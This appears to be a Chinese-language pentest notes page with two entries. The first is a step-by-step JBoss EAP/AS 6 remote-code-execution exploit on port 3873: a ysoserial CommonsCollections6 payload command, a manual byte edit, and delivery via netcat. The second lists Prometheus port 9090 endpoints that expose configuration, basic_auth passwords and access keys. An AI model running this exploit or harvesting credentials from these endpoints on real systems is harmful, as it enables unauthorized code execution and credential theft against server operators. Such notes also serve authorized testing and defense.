
### JBoss 3873
*  JBoss EAP/AS <= 6.* RCE 
*  3873

1. 生成反序列化数据包

```
java -jar ysoserial-0.0.6-SNAPSHOT-all.jar CommonsCollections6 'touch /tmp/pwn.txt' > /tmp/1.ser
```
2. 增加4个字节，修改为如下红色的部分
<img width="573" alt="image" src="https://user-images.githubusercontent.com/2935865/165783315-c37e4c44-d344-46d5-91cd-80cf02939935.png">

3. 发送Payload: `cat /tmp/1.ser |nc 192.168.2.1 3873`

- <https://s3.amazonaws.com/files.joaomatosf.com/slides/alligator_slides.pdf>
- <https://jspin.re/jboss-eap-as-6-rce-a-little-bit-beyond-xac-xed/>

这里参考了漏洞百出`@520`师傅的文章

### Prometheus 9090
根据绿盟的这篇[云原生服务风险测绘分析（四）：Prometheus](https://mp.weixin.qq.com/s/ATsGMQOzFPEFYamp45euew)，Prometheus默认使用9090端口占比94%，所以新增的了默认的9090端口探测，Prometheus敏感接口有如下几个：
- `/api/v1/status/config`
    - 服务相关的配置文件内容，文件格式为YAML。如果返回包有`basic_auth`可以获取到密码。实际环境里面这个返回包有`ACCESS_KEY`但是`ACCESS_SECRET`打码，可以作为信息收集的渠道
- `/targets`
    - 服务器状态可视化
- `/api/v1/status/buildinfo`
    - 返回Prometheus服务的构建信息，其中包括Prometheus版本、Go版本、构建日期等敏感信息
